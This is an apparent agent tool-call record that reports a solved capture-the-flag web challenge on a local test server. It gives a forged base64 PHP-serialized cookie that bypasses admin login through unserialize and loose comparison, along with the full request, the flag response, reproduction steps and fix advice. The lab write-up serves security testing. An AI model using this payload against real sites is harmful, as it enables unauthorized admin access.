# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"成功请求 Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtiOjE7fQ== -\u003e 200 含 Welcome Admin 与 flag；基线 admin/admin、admin'-- -、password[]=x 等均失败。","parameter":"Cookie: creds","payload":"YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtiOjE7fQ==","reproduction":"1) POST /index.php 提交 username=admin\u0026password=wrongpass，响应 302 并下发 Set-Cookie: creds=base64(serialize(array(username,password)))，确认凭证由客户端 cookie 承载；2) 将解码后的序列化串中 password 改为布尔 true：a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";b:1;}，base64 后作为 Cookie 发送；3) GET /index.php 返回 200，页面显示 Welcome Admin 并回显 flag{f42b6ccb-617d-4aad-b3ea-f96f1d1c85a3}。对照：password 为字符串 admin、整数 1、null、空串、数组时均返回 not the admin，仅布尔 true 通过；携对象 stdClass 时触发 Cannot use object of type stdClass as array (index.php:83)，证明服务端对 cookie 执行 unserialize。","request":"GET /index.php HTTP/1.1\r\nHost: 127.0.0.1:32921\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtiOjE7fQ==\r\n\r\n","response":"HTTP/1.1 200 OK\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nContent-Type: text/html; charset=UTF-8\r\n\r\n...\u003ccenter\u003e\u003ch2\u003eWelcome Admin\u003c/h2\u003e\u003c/center\u003e\u003ccenter\u003e\u003ch3\u003eCongratulations, here is the flag: flag{f42b6ccb-617d-4aad-b3ea-f96f1d1c85a3}\u003c/h3\u003e\u003c/center\u003e","severity":"critical","solution":"不要把认证凭证序列化后交给客户端；改用服务端 session 保存身份，cookie 仅存不可伪造的会话 ID；对输入做严格类型与字符串校验，使用 === 全等比较并对口令做 password_hash/password_verify；禁止对不可信 cookie 执行 unserialize（如需序列化改用 JSON 并签名）。","summary":"登录凭证以 base64(PHP serialize) 形式存放在客户端 cookie creds 中，服务端直接 unserialize 后做认证判定，且口令比较使用松散比较。攻击者只需构造 creds=a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";b:1;}（布尔 true），即可通过认证获得管理员会话并读取 flag，无需任何有效口令。","target":"http://127.0.0.1:32921/index.php","title":"Cookie 反序列化+松散比较导致管理员登录绕过 / Admin auth bypass via unserialize cookie and loose comparison","type":"auth-bypass"},"identifier":"report_auth_bypass"}
```

